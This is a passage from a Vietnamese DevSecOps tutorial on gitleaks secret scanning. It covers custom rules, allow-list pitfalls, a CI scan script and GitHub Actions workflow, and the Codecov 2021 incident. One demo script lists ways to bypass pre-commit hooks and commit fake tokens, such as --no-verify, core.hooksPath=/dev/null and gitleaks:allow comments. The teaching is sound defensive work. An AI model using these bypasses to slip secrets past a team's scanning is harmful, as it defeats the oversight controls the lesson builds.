  ['mật khẩu 5 ký tự', 'src/db.env', dbUrl('abc12'), true],
];

const r = repo('dso22-rules');
r.write('.gitleaks.toml', config);
r.commit('config');
let wrong = 0;
for (const [label, file, text, expected] of cases) {
  r.write(file, text);
  r.git('add', '-f', file);
  const found = leaks(r.dir, ['git', '--pre-commit', '--staged']).map((f) =&gt; f.RuleID);
  const ok = (found.length &gt; 0) === expected;
  if (!ok) wrong++;
  console.log(&#96;&#36;{ok ? 'ĐÚNG' : 'SAI '}  &#36;{label.padEnd(42)} muốn &#36;{expected ? 'CHẶN' : 'cho qua'} → &#36;{found.length ? 'CHẶN (' + found.join(',') + ')' : 'cho qua'}&#96;);
  r.git('rm', '-q', '--cached', file);
  fs.rmSync(path.join(r.dir, file));
}
console.log(&#96;&#36;{cases.length - wrong}/&#36;{cases.length} ca đúng kỳ vọng&#96;);</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/02-quy-tac.mjs</code></pre>
<div class="out">ĐÚNG  mật khẩu Postgres ngẫu nhiên               muốn CHẶN → CHẶN (labflow-db-url)
ĐÚNG  Redis không có tên người dùng              muốn CHẶN → CHẶN (labflow-db-url)
ĐÚNG  chỗ điền &#36;{DB_PASSWORD}                    muốn cho qua → cho qua
ĐÚNG  chỗ điền &lt;password&gt;                        muốn cho qua → cho qua
ĐÚNG  chỗ điền CHANGE_ME                         muốn cho qua → cho qua
ĐÚNG  mật khẩu giả, đúng trong test/fixtures/    muốn cho qua → cho qua
ĐÚNG  mật khẩu giả đó, nhưng nằm ở src/          muốn CHẶN → CHẶN (labflow-db-url)
ĐÚNG  mật khẩu lạ nằm trong test/fixtures/       muốn CHẶN → CHẶN (labflow-db-url)
SAI   mật khẩu 5 ký tự                           muốn CHẶN → cho qua
8/9 ca đúng kỳ vọng</div>
<p>Dòng <code>SAI</code> được để lại có chủ ý. Quy tắc đòi mật khẩu từ 6 ký tự (<code>{6,}</code>) để bớt kêu nhầm, và cái giá là mật khẩu 5 ký tự đi lọt. Quy tắc nào cũng đứng giữa hai lỗi: <strong>false positive</strong> (dương tính giả: kêu mà không có gì, như chuông báo cháy kêu vì khói bánh mì) và <strong>false negative</strong> (âm tính giả: có mà không kêu). Có ca thử thì bạn <em>biết</em> mình đã chọn gì.</p>
<p>gitleaks còn cho đặt <code>entropy</code> (độ hỗn loạn: chuỗi càng ngẫu nhiên điểm càng cao) để bỏ qua chuỗi quá “hiền”. Với mật khẩu do người đặt thì cẩn thận: mật khẩu yếu có entropy thấp mà vẫn mở được cơ sở dữ liệu. Vì thế tệp trên không đặt nó.</p>
<h3>Allow-list: ngoại lệ hẹp, có lý do, có hạn</h3>
<p><strong>Allow-list</strong> (danh sách cho phép) giống danh sách khách được miễn soát ở cổng. Ghi “mọi người đi từ cửa bên” thì kẻ gian cũng đi cửa bên. Ghi “anh An, thẻ số này, tới hết tháng 3” thì ổn. Cùng bốn tệp, thử ba cách viết:</p>
<ul>
<li>(a) <code>test/fixtures/db.env</code>: mật khẩu giả của cơ sở dữ liệu test. <strong>Chỉ tệp này</strong> đáng được cho qua.</li>
<li>(b) <code>test/fixtures/real.env</code>: một mật khẩu lạ lọt vào thư mục test.</li>
<li>(c) <code>src/db.env</code>: mật khẩu giả bị chép sang mã chạy thật.</li>
<li>(d) <code>test/fixtures/ci.env</code>: một token GitHub (giả) trong thư mục test.</li></ul>
<pre><code class="language-javascript">// Các cách viết allow-list cho CÙNG bốn tệp. Chỉ tệp (a) đáng được cho qua.
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, rand, dbUrl, fakeToken, leaks } from './lib.mjs';

const full = fs.readFileSync(path.join(here, 'gitleaks.toml'), 'utf8');
const base = full.slice(0, full.indexOf('# Ngoại lệ hẹp'));
const variants = {
  'A. chỉ theo thư mục': &#96;[[allowlists]]&#92;npaths = ['''^test/''']&#92;n&#96;,
  'B. thư mục + giá trị, quên condition': &#96;[[allowlists]]&#92;ntargetRules = ["labflow-db-url"]&#92;npaths = ['''^test/fixtures/''']&#92;nregexes = ['''^fixture-only-password$''']&#92;n&#96;,
  'C. thư mục VÀ giá trị (condition AND)': full.slice(full.indexOf('# Ngoại lệ hẹp')),
};
const files = [
  ['a', 'test/fixtures/db.env', dbUrl('fixture-only-password')],
  ['b', 'test/fixtures/real.env', dbUrl(rand(16))],
  ['c', 'src/db.env', dbUrl('fixture-only-password')],
  ['d', 'test/fixtures/ci.env', &#96;TOKEN=&#36;{fakeToken()}&#92;n&#96;],
];

console.log('tệp bị chặn?                            ' + files.map(([k]) =&gt; &#96;(&#36;{k})&#96;.padEnd(9)).join(''));
for (const [name, block] of [['0. không có ngoại lệ', ''], ...Object.entries(variants)]) {
  const r = repo('dso22-allow');
  r.write('.gitleaks.toml', base + block);
  r.commit('config');
  for (const [, file, text] of files) r.write(file, text);
  r.git('add', '-A', '-f');
  const hit = new Set(leaks(r.dir, ['git', '--pre-commit', '--staged']).map((f) =&gt; f.File));
  console.log(name.padEnd(40) + files.map(([, f]) =&gt; (hit.has(f) ? 'CHẶN' : 'lọt').padEnd(9)).join(''));
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/03-ngoai-le.mjs</code></pre>
<div class="out">tệp bị chặn?                            (a)      (b)      (c)      (d)
0. không có ngoại lệ                    CHẶN     CHẶN     CHẶN     CHẶN
A. chỉ theo thư mục                     lọt      lọt      CHẶN     lọt
B. thư mục + giá trị, quên condition    lọt      lọt      lọt      CHẶN
C. thư mục VÀ giá trị (condition AND)   lọt      CHẶN     CHẶN     CHẶN</div>
<p>Cách A tắt cả thư mục, nên token thật cũng lọt. Cách C là cách duy nhất cho qua đúng một tệp (a). Cách B nhìn rất giống C, chỉ thiếu một dòng.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — khai cả <code>paths</code> lẫn <code>regexes</code> và tưởng phải khớp cả hai.</strong> Theo README, khi có nhiều tiêu chí, <code>condition</code> mặc định là <code>OR</code>: khớp <em>một</em> là được bỏ qua. Ở dòng B, mật khẩu lạ trong <code>test/fixtures/</code> lọt (khớp đường dẫn) và mật khẩu giả ở <code>src/</code> cũng lọt (khớp giá trị). Cách tránh: ghi <code>condition = "AND"</code>, gắn <code>targetRules</code> (chỉ áp cho quy tắc nêu tên), và có ca thử cho thứ <em>phải</em> bị chặn.</p></div>
<p>Còn hai cách bỏ qua khác đã gặp ở bài 1.3: chú thích <code>gitleaks:allow</code> trên dòng, và tệp <code>.gitleaksignore</code> chứa <strong>fingerprint</strong> (vân tay: mã định danh của một cảnh báo; README ghi tính năng này còn thử nghiệm).</p>
<table><thead><tr><th>Cách</th><th>Phạm vi</th><th>Nên dùng khi</th></tr></thead><tbody>
<tr><td><code>gitleaks:allow</code></td><td>Một dòng</td><td>Chuỗi ví dụ rõ ràng, người review nhìn thấy ngay trên diff.</td></tr>
<tr><td><code>.gitleaksignore</code></td><td>Đúng một cảnh báo</td><td>Cảnh báo cũ đã xử lý, đã thu hồi khoá.</td></tr>
<tr><td><code>[[allowlists]]</code> + <code>AND</code></td><td>Một lớp trường hợp hẹp</td><td>Dữ liệu giả lặp lại nhiều nơi. Ghi chủ và ngày rà lại trong <code>description</code>.</td></tr>
<tr><td><code>disabledRules</code></td><td>Cả một quy tắc</td><td>Hiếm. Cần người phụ trách bảo mật đồng ý.</td></tr></tbody></table>
<p>Nhớ thêm một điều: cổng CI ở mục dưới chạy với <code>--ignore-gitleaks-allow</code> và lấy cấu hình từ nhánh đích. Vì vậy chú thích <code>gitleaks:allow</code> <em>không</em> có tác dụng ở bước quét PR, nhưng hook và bước quét khi push vào <code>main</code> (không có cờ đó) vẫn tôn trọng nó. Một lần đẩy thẳng vào <code>main</code> kèm chú thích này sẽ qua cả hai. Còn ngoại lệ mới trong <code>.gitleaks.toml</code> phải được gộp bằng một PR riêng trước thì CI mới tôn trọng. Đội muốn nới thì bỏ cờ đó và dựa vào người review.</p>
<p>gitleaks không tự hiểu “ngày rà lại” trong <code>description</code>: đó là chữ cho người đọc. Muốn hết hạn thật thì phải có người hoặc script kiểm, như tệp ngoại lệ ở bài 1.3.</p>
<h3>--no-verify và những đường lách khác</h3>
<p>Tài liệu Git ghi rõ: hook <code>pre-commit</code> bỏ qua được bằng <code>--no-verify</code>. Đó không phải đường duy nhất. <code>04-vuot-hook.mjs</code> bật hook rồi thử đưa token giả vào bằng nhiều cách:</p>
<pre><code class="language-javascript">// Những đường đưa một token GIẢ vào lịch sử dù "đã có hook". Mọi thứ ở trong tmp/.
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, run, fakeToken } from './lib.mjs';

const r = repo('dso22-bypass');
const hook = path.join(r.dir, '.githooks/pre-commit');
r.write('.githooks/pre-commit', fs.readFileSync(path.join(here, 'pre-commit'), 'utf8'));
fs.chmodSync(hook, 0o755);
r.commit('chore: init');
const base = r.head();
r.git('config', 'core.hooksPath', '.githooks');

let n = 0;
const token = (suffix = '') =&gt; { n++; r.write(&#96;leak&#36;{n}.js&#96;, &#96;const t = '&#36;{fakeToken()}';&#36;{suffix}&#92;n&#96;); r.git('add', '-A'); };
const report = (label, result) =&gt; console.log(&#96;&#36;{label.padEnd(46)} &#36;{result.status === 0 ? 'COMMIT ĐƯỢC TẠO' : 'bị chặn'}&#96;);
const reset = () =&gt; { r.git('reset', '-q', '--hard'); };

token(); report('0. git commit bình thường', r.git('commit', '-qm', 'x')); reset();
token(); report('1. git commit --no-verify', r.git('commit', '-qm', 'x', '--no-verify'));
token(); report('2. git -c core.hooksPath=/dev/null commit', r.git('-c', 'core.hooksPath=/dev/null', 'commit', '-qm', 'x'));
fs.chmodSync(hook, 0o644);
token(); report('3. tệp hook mất quyền chạy (chmod -x)', r.git('commit', '-qm', 'x', '--', &#96;leak&#36;{n}.js&#96;));
fs.chmodSync(hook, 0o755); r.git('checkout', '-q', '--', '.githooks');
token(' // gitleaks:allow'); report('4. thêm chú thích gitleaks:allow', r.git('commit', '-qm', 'x'));

const clone = path.resolve('tmp/dso22-bypass-clone');
fs.rmSync(clone, { recursive: true, force: true });
run('.', 'git', 'clone', '-q', r.dir, clone);
fs.writeFileSync(path.join(clone, 'new.js'), &#96;const t = '&#36;{fakeToken()}';&#92;n&#96;);
run(clone, 'git', 'add', '-A');
report('5. bản clone mới, chưa đặt core.hooksPath', run(clone, 'git', 'commit', '-qm', 'x'));

r.git('switch', '-qc', 'side', base);
token(); r.git('commit', '-qm', 'x', '--no-verify');
r.git('switch', '-q', 'main');
report('6. git merge một nhánh đã chứa token', r.git('merge', '-q', '--no-ff', '-m', 'merge side', 'side'));
console.log('7. sửa tệp ngay trên web của GitHub/GitLab    (hook ở máy bạn không chạy — không mô phỏng)');</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/04-vuot-hook.mjs</code></pre>
<div class="out">0. git commit bình thường                      bị chặn
1. git commit --no-verify                      COMMIT ĐƯỢC TẠO
2. git -c core.hooksPath=/dev/null commit      COMMIT ĐƯỢC TẠO
3. tệp hook mất quyền chạy (chmod -x)          COMMIT ĐƯỢC TẠO
4. thêm chú thích gitleaks:allow               COMMIT ĐƯỢC TẠO
5. bản clone mới, chưa đặt core.hooksPath      COMMIT ĐƯỢC TẠO
6. git merge một nhánh đã chứa token           COMMIT ĐƯỢC TẠO
7. sửa tệp ngay trên web của GitHub/GitLab    (hook ở máy bạn không chạy — không mô phỏng)</div>
<p>Phần lớn không cần ý xấu. Ca 3 và 5 là chuyện thường ngày: người mới clone về quên đặt cấu hình, tệp mất quyền chạy khi chép qua máy khác (khi đó Git chỉ in một dòng gợi ý rồi làm tiếp). Ca 6: <code>git merge</code> không gọi <code>pre-commit</code>; Git có hook riêng là <code>pre-merge-commit</code>, mà ở đây chưa cài.</p>
<p>Có một đường “lách” nằm sẵn trong cấu hình, chẳng cần lệnh nào: tệp khớp allow-list đường dẫn mặc định (<code>package-lock.json</code>, <code>node_modules/</code>…, xem mục “Quy tắc riêng”) đi qua cả hook lẫn CI.</p>
<p>Đừng cố “khoá” <code>--no-verify</code> bằng mẹo. Máy là của lập trình viên, họ sửa được mọi thứ trên đó. Hook phải nhanh và ít kêu nhầm để người ta <em>muốn</em> giữ nó; còn việc bắt buộc đặt ở nơi họ không tự sửa được.</p>
<h3>Cổng CI: quét đúng commit, không tin cấu hình của chính PR</h3>
<p><strong>PR</strong> (<em>pull request</em>, yêu cầu gộp nhánh) có <strong>nhánh đích</strong> (base) và đầu nhánh mới (head). Cổng CI cần làm bốn việc, mỗi việc chặn một đường lách:</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Quét mọi commit từ base tới head</div><div class="lz-nsub">Token thêm rồi xoá vẫn nằm trong lịch sử.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Lấy cấu hình và danh sách bỏ qua từ base</div><div class="lz-nsub">PR không được tự viết luật chấm cho chính nó.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Soi cả thay đổi nằm trong commit merge</div><div class="lz-nsub"><code>git log</code> mặc định không in diff của commit merge.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Thiếu commit thì báo hỏng</div><div class="lz-nsub">Bài 1.2 đã thấy: mốc sai làm gitleaks quét 0 commit mà vẫn thoát 0.</div></div></div></div>
<p>Script <code>ci-scan.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Cổng CI: quét đúng các commit của PR, bằng cấu hình của NHÁNH ĐÍCH.
# Cách dùng: ci-scan.sh BASE_SHA HEAD_SHA   (thoát 0 sạch, 7 có bí mật, khác = hỏng)
set -euo pipefail
base=&#36;{1:?missing base sha}
head=&#36;{2:?missing head sha}

for sha in "$base" "$head"; do
  if ! git rev-parse --verify --quiet "$sha^{commit}" &gt;/dev/null; then
    echo "ci-scan: commit $sha is not in this clone (shallow checkout?)" &gt;&amp;2
    exit 2
  fi
done

work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT
# Bản clone KHÔNG checkout: không có .gitleaksignore hay cấu hình của PR trên đĩa
git clone --quiet --no-checkout . "$work/repo"
git show "$base:.gitleaks.toml" &gt; "$work/gitleaks.toml"
# Danh sách bỏ qua cũng lấy từ nhánh đích (nếu có)
if git cat-file -e "$base:.gitleaksignore" 2&gt;/dev/null; then
  git show "$base:.gitleaksignore" &gt; "$work/.gitleaksignore"
fi

gitleaks git --config "$work/gitleaks.toml" --ignore-gitleaks-allow &#92;
  --gitleaks-ignore-path "$work" &#92;
  --log-opts="--diff-merges=first-parent $base..$head" &#92;
  --redact --verbose --no-banner --no-color --exit-code 7 "$work/repo"</code></pre>
<p><code>05-ci.mjs</code> dựng sáu PR và chấm mỗi cái bằng bốn kiểu cổng:</p>
<pre><code class="language-javascript">// So bốn kiểu "cổng CI" trên cùng các PR. git, gitleaks, ci-scan.sh đều chạy THẬT.
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, run, fakeToken } from './lib.mjs';

const script = path.join(here, 'ci-scan.sh');
const config = fs.readFileSync(path.join(here, 'gitleaks.toml'), 'utf8');
const secretLine = () =&gt; &#96;const t = '&#36;{fakeToken()}';&#92;n&#96;;

const prs = {
  'PR sạch': (r) =&gt; { r.write('src/a.js', 'export const room = "LAB-201";&#92;n'); r.commit('a'); },
  'thêm token rồi xoá ở commit sau': (r) =&gt; {
    r.write('src/a.js', secretLine()); r.commit('a');
    r.write('src/a.js', 'export {};&#92;n'); r.commit('b');
  },
  'token + tự nới .gitleaks.toml': (r) =&gt; {
    r.write('src/a.js', secretLine());
    r.write('.gitleaks.toml', config + "&#92;n[[allowlists]]&#92;npaths = ['''^src/''']&#92;n"); r.commit('a');
  },
  'token + chú thích gitleaks:allow': (r) =&gt; { r.write('src/a.js', secretLine().trim() + ' // gitleaks:allow&#92;n'); r.commit('a'); },
  'token + thêm .gitleaksignore': (r) =&gt; {
    r.write('src/a.js', secretLine()); r.commit('a');
    r.write('.gitleaksignore', &#96;&#36;{r.head()}:src/a.js:github-pat:1&#92;n&#96;); r.commit('b');
  },
  'token nhét vào chính commit merge': (r) =&gt; {
    r.git('switch', '-qc', 'side'); r.write('side.txt', 's&#92;n'); r.commit('s');
    r.git('switch', '-q', 'feat'); r.write('feat.txt', 'f&#92;n'); r.commit('f');
    r.git('merge', '-q', '--no-ff', '--no-commit', 'side');
    r.write('src/a.js', secretLine()); r.commit('merge side');
  },
};

const word = (code) =&gt; (code === 0 ? 'xanh' : code === 7 || code === 1 ? 'ĐỎ' : &#96;hỏng(&#36;{code})&#96;);
console.log('PR'.padEnd(36) + 'pre-commit entry'.padEnd(19) + 'gitleaks dir'.padEnd(15) + 'git base..head'.padEnd(17) + 'ci-scan.sh');
let last;
for (const [name, build] of Object.entries(prs)) {
  const r = repo('dso22-ci');
  r.write('.gitleaks.toml', config); r.write('README.md', 'LabFlow&#92;n'); r.commit('init');
  const base = r.head();
  r.git('switch', '-qc', 'feat');
  build(r);
  const head = r.head();
  const gl = (...a) =&gt; run(r.dir, 'gitleaks', ...a, '--redact', '--no-banner', '--log-level', 'error').status;
  const hookEntry = gl('git', '--pre-commit', '--staged'); // lệnh của hook, chạy trên checkout sạch của CI
  const dirScan = gl('dir', '.');
  const range = gl('git', &#96;--log-opts=&#36;{base}..&#36;{head}&#96;);
  const ci = run(r.dir, 'bash', script, base, head).status;
  console.log(name.padEnd(36) + word(hookEntry).padEnd(19) + word(dirScan).padEnd(15) + word(range).padEnd(17) + word(ci));
  if (name === 'PR sạch') last = { dir: r.dir, base, head };
}

// Checkout nông (chỉ 1 commit): nhánh đích không có trong bản clone
const shallow = path.resolve('tmp/dso22-shallow');
fs.rmSync(shallow, { recursive: true, force: true });
run('.', 'git', 'clone', '-q', '--depth', '1', &#96;file://&#36;{last.dir}&#96;, shallow);
const s = run(shallow, 'bash', script, last.base, last.head);
console.log(&#96;&#92;ncheckout nông (--depth 1): exit &#36;{s.status}&#96;);
console.log(s.stderr.trim().replace(/[0-9a-f]{40}/, (x) =&gt; x.slice(0, 7) + '…'));</code></pre>
<pre><code class="language-bash">chmod +x chay/dso-2-2-pre-commit/ci-scan.sh
node chay/dso-2-2-pre-commit/05-ci.mjs</code></pre>
<div class="out">PR                                  pre-commit entry   gitleaks dir   git base..head   ci-scan.sh
PR sạch                             xanh               xanh           xanh             xanh
thêm token rồi xoá ở commit sau     xanh               xanh           ĐỎ               ĐỎ
token + tự nới .gitleaks.toml       xanh               xanh           xanh             ĐỎ
token + chú thích gitleaks:allow    xanh               xanh           xanh             ĐỎ
token + thêm .gitleaksignore        xanh               ĐỎ             xanh             ĐỎ
token nhét vào chính commit merge   xanh               ĐỎ             xanh             ĐỎ

checkout nông (--depth 1): exit 2
ci-scan: commit af2a6fe… is not in this clone (shallow checkout?)</div>
<p>Đọc theo cột. “pre-commit entry” (lệnh của hook đem chạy trên CI) xanh cả sáu: vô dụng. <code>gitleaks dir</code> chỉ thấy tệp đang có. <code>git base..head</code> viết đơn giản bị bốn kiểu qua mặt. <code>ci-scan.sh</code> xanh đúng một dòng: PR sạch. Dòng cuối của output là checkout nông (<em>shallow</em>: chỉ tải commit mới nhất), script thoát 2 chứ không giả vờ sạch.</p>
<div class="callout warn"><p>Giới hạn của <code>--diff-merges=first-parent</code>: nếu nhánh của bạn vừa merge <code>main</code> vào, diff của commit merge đó gồm cả phần mới của <code>main</code>, nên cảnh báo vốn thuộc <code>main</code> có thể hiện lại trên PR. Hãy xem đường dẫn và commit trước khi đổ lỗi cho tác giả PR.</p></div>
<p>Workflow GitHub Actions (tệp mô tả đường ống) gọi script đó. Tải gitleaks theo đúng phiên bản và kiểm <strong>checksum</strong> (mã băm của tệp tải về) trước khi chạy:</p>
<pre><code class="language-yaml">name: secret-scan
on:
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  gitleaks:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          fetch-depth: 0 # đủ lịch sử để có commit của nhánh đích
          persist-credentials: false
      - name: Install gitleaks with a pinned checksum
        env:
          VERSION: '8.30.1'
          SHA256: '551f6fc83ea457d62a0d98237cbad105af8d557003051f41f3e7ca7b3f2470eb'
        run: |
          cd "$RUNNER_TEMP"
          file="gitleaks_&#36;{VERSION}_linux_x64.tar.gz"
          curl -sSfLO "https://github.com/gitleaks/gitleaks/releases/download/v&#36;{VERSION}/&#36;{file}"
          echo "&#36;{SHA256}  &#36;{file}" | sha256sum -c -
          tar -xzf "$file" gitleaks
          echo "$RUNNER_TEMP" &gt;&gt; "$GITHUB_PATH"
      - name: Scan the commits of this pull request
        if: github.event_name == 'pull_request'
        env:
          BASE_SHA: &#36;{{ github.event.pull_request.base.sha }}
          HEAD_SHA: &#36;{{ github.event.pull_request.head.sha }}
        run: ./scripts/ci-scan.sh "$BASE_SHA" "$HEAD_SHA"
      - name: Scan the whole history of main
        if: github.event_name == 'push'
        run: gitleaks git --log-opts="--all --full-history --diff-merges=first-parent" --redact --no-banner .</code></pre>
<p>Trong repo thật: tệp này vào <code>.github/workflows/</code>, script vào <code>scripts/ci-scan.sh</code> (có quyền chạy), và <code>.gitleaks.toml</code> phải có sẵn trên nhánh đích. PR đầu tiên thêm tệp cấu hình sẽ đỏ vì nhánh đích chưa có nó; gộp riêng phần cấu hình trước. Cuối cùng soát cú pháp mọi thứ bằng <code>07-kiem.mjs</code>:</p>
<pre><code class="language-javascript">// Soát cú pháp: shellcheck cho hai script, actionlint cho workflow, js-yaml cho hai tệp YAML.
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';
import { here, run } from './lib.mjs';

for (const [cmd, ...args] of [['shellcheck', 'pre-commit'], ['shellcheck', 'ci-scan.sh'], ['actionlint', '-no-color', 'secret-scan.yml']]) {
  const r = run(here, cmd, ...args);
  console.log(&#96;$ &#36;{[cmd, ...args].join(' ')}  → exit &#36;{r.status}&#96;);
  if (r.stdout) console.log(r.stdout.trim());
}
for (const f of ['pre-commit-config.yaml', 'secret-scan.yml']) {
  const doc = yaml.load(fs.readFileSync(path.join(here, f), 'utf8'));
  console.log(&#96;js-yaml đọc &#36;{f}: &#36;{Object.keys(doc).join(', ')}&#96;);
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/07-kiem.mjs</code></pre>
<div class="out">$ shellcheck pre-commit  → exit 0
$ shellcheck ci-scan.sh  → exit 0
$ actionlint -no-color secret-scan.yml  → exit 0
js-yaml đọc pre-commit-config.yaml: minimum_pre_commit_version, repos
js-yaml đọc secret-scan.yml: name, on, permissions, jobs</div>
<p>Bước cuối chạy khi có push vào <code>main</code>: quét toàn lịch sử. Lệnh dài hơn <code>gitleaks git .</code> vì một lý do: gitleaks đọc lịch sử qua <code>git log</code>, mà <code>git log</code> mặc định không in diff của commit merge. Token chỉ nằm trong commit merge thì <code>gitleaks git .</code> thoát 0. Ba tuỳ chọn trong <code>--log-opts</code>:</p>
<table><thead><tr><th>Tuỳ chọn</th><th>Nghĩa</th></tr></thead><tbody>
<tr><td><code>--all</code></td><td>Đi từ mọi ref (nhánh, thẻ…) có trong bản clone, không chỉ nhánh đang đứng.</td></tr>
<tr><td><code>--full-history</code></td><td>Không để Git rút gọn bớt lịch sử.</td></tr>
<tr><td><code>--diff-merges=first-parent</code></td><td>Với commit merge, in phần khác so với cha thứ nhất (nhánh đang nhận merge).</td></tr></tbody></table>
<p>Cái giá: một token thêm trên nhánh rồi gộp bằng commit merge sẽ bị báo <strong>hai lần</strong> (ở commit gốc và ở commit merge). Baseline hay <code>.gitleaksignore</code> phải ghi đủ cả hai. Và vì có <code>--all</code>, bí mật trên một nhánh chưa gộp mà job đã tải về cũng làm bước này đỏ. Repo có nợ cũ thì bước này đỏ ngay; xử lý bằng baseline có người nhận như bài 1.3, đừng tắt bước.</p>
<h4>Những chỗ “xanh” dễ hiểu lầm: tự chạy để thấy</h4>
<p><code>09-pham-vi.mjs</code> kiểm bốn điều: lệnh của hook khi khu chờ rỗng, token trong commit merge, số lần bị báo, và các đường dẫn mặc định bị bỏ qua. Mã 0 = không thấy gì, 7 = thấy.</p>
<pre><code class="language-javascript">// Những chỗ "xanh" dễ hiểu lầm. git, gitleaks, ci-scan.sh đều chạy THẬT, trong kho tạm.
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, run, fakeToken, dbUrl, rand, leaks } from './lib.mjs';

const config = fs.readFileSync(path.join(here, 'gitleaks.toml'), 'utf8');
const gl = (r, ...a) =&gt; run(r.dir, 'gitleaks', ...a, '--redact', '--no-banner', '--log-level', 'error', '--exit-code', '7').status;
const show = (label, code) =&gt; console.log(&#96;&#36;{label.padEnd(62)} exit &#36;{code}&#96;);
const start = (name) =&gt; {
  const r = repo(name);
  r.write('.gitleaks.toml', config); r.write('README.md', 'LabFlow&#92;n'); r.commit('init');
  return r;
};
const secretLine = () =&gt; &#96;const t = '&#36;{fakeToken()}';&#92;n&#96;;

console.log('1) token ĐÃ commit, khu chờ rỗng');
const a = start('dso22-scope-a');
a.write('src/a.js', secretLine()); a.commit('a');
show('lệnh của hook gitleaks (git --pre-commit --staged)', gl(a, 'git', '--pre-commit', '--staged'));
show('gitleaks dir .', gl(a, 'dir', '.'));
show('gitleaks git .', gl(a, 'git', '.'));

console.log('&#92;n2) token chỉ nằm trong commit merge, rồi bị xoá');
const m = start('dso22-scope-m');
m.git('switch', '-qc', 'side'); m.write('side.txt', 's&#92;n'); m.commit('s');
m.git('switch', '-q', 'main'); m.write('main.txt', 'm&#92;n'); m.commit('m');
m.git('merge', '-q', '--no-ff', '--no-commit', 'side');
m.write('src/a.js', secretLine()); m.commit('merge side');
m.write('src/a.js', 'export {};&#92;n'); m.commit('remove');
show('gitleaks git .', gl(m, 'git', '.'));
show('gitleaks git --log-opts="… --diff-merges=first-parent" .', gl(m, 'git', '--log-opts=--all --full-history --diff-merges=first-parent', '.'));


console.log('&#92;n3) token thêm trên nhánh, gộp bằng --no-ff: mỗi lệnh báo mấy phát hiện?');
const d = start('dso22-scope-d');
d.git('switch', '-qc', 'side'); d.write('src/a.js', secretLine()); d.commit('a');
d.git('switch', '-q', 'main'); d.git('merge', '-q', '--no-ff', '-m', 'merge side', 'side');
console.log(&#96;gitleaks git .: &#36;{leaks(d.dir, ['git', '.']).length}&#96;);
console.log(&#96;thêm --diff-merges=first-parent: &#36;{leaks(d.dir, ['git', '--log-opts=--all --full-history --diff-merges=first-parent', '.']).length}&#96;);

console.log('&#92;n4) cổng CI với [extend] useDefault = true');
for (const [file, text] of [
  ['src/a.js', secretLine()],
  ['package-lock.json', &#96;{ "token": "&#36;{fakeToken()}" }&#92;n&#96;],
  ['node_modules/x/a.js', secretLine()],
  ['node_modules/x/db.env', dbUrl(rand(16))],
  ['.gitleaks.toml', &#96;&#36;{config}&#92;n# &#36;{secretLine()}&#96;],
]) {
  const r = start('dso22-scope-p');
  const base = r.head();
  r.write(file, text); r.git('add', '-f', file); r.git('commit', '-qm', 'a');
  show(&#96;ci-scan.sh, bí mật giả trong &#36;{file}&#96;, run(r.dir, 'bash', path.join(here, 'ci-scan.sh'), base, r.head()).status);
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/09-pham-vi.mjs</code></pre>
<div class="out">1) token ĐÃ commit, khu chờ rỗng
lệnh của hook gitleaks (git --pre-commit --staged)             exit 0
gitleaks dir .                                                 exit 7
gitleaks git .                                                 exit 7

2) token chỉ nằm trong commit merge, rồi bị xoá
gitleaks git .                                                 exit 0
gitleaks git --log-opts="… --diff-merges=first-parent" .       exit 7

3) token thêm trên nhánh, gộp bằng --no-ff: mỗi lệnh báo mấy phát hiện?
gitleaks git .: 1
thêm --diff-merges=first-parent: 2

4) cổng CI với [extend] useDefault = true
ci-scan.sh, bí mật giả trong src/a.js                          exit 7
ci-scan.sh, bí mật giả trong package-lock.json                 exit 0
ci-scan.sh, bí mật giả trong node_modules/x/a.js               exit 0
ci-scan.sh, bí mật giả trong node_modules/x/db.env             exit 0
ci-scan.sh, bí mật giả trong .gitleaks.toml                    exit 0</div>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không chạy job trên GitHub) — trên repo thử của bạn, cần thấy:</strong> PR chứa token giả làm job <code>gitleaks</code> đỏ ở bước quét; PR sạch thì xanh. actionlint chỉ chứng minh tệp đúng cú pháp. <strong>Đạt khi</strong> thấy cả hai màu.</p></div>
<p>Còn một lỗ mà script không tự vá được: workflow và chính <code>ci-scan.sh</code> cũng nằm trong PR, người viết PR sửa được. Phần chặn phải nằm trong cài đặt repo: đặt job này làm <strong>required check</strong> (kiểm tra bắt buộc mới được gộp), và yêu cầu người phụ trách duyệt mọi thay đổi ở <code>.github/</code>, <code>scripts/</code>, <code>.gitleaks.toml</code>, <code>.gitleaksignore</code> bằng tệp <strong>CODEOWNERS</strong> (khai ai sở hữu đường dẫn nào). Cách dựng required check: <a href="/courses/github-actions/learn?lessonSlug=ga-14-1-cong-chat-luong">GitHub Actions 14.1</a>.</p>
<h3>Sự cố thật: Codecov 2021, một script tải về bị sửa</h3>
<p><strong>Codecov</strong> là dịch vụ đo độ phủ test. Nhiều đường ống CI tải script <strong>Bash Uploader</strong> của họ về rồi chạy. Theo <a href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">trang thông báo bảo mật chính thức của Codecov</a> (tháng 4/2021), script này đã bị sửa để gửi biến môi trường của CI, trong đó có bí mật, ra ngoài. Khách hàng phải <strong>xoay</strong> (<em>rotate</em>: thu hồi giá trị cũ, cấp giá trị mới) toàn bộ bí mật CI.</p>
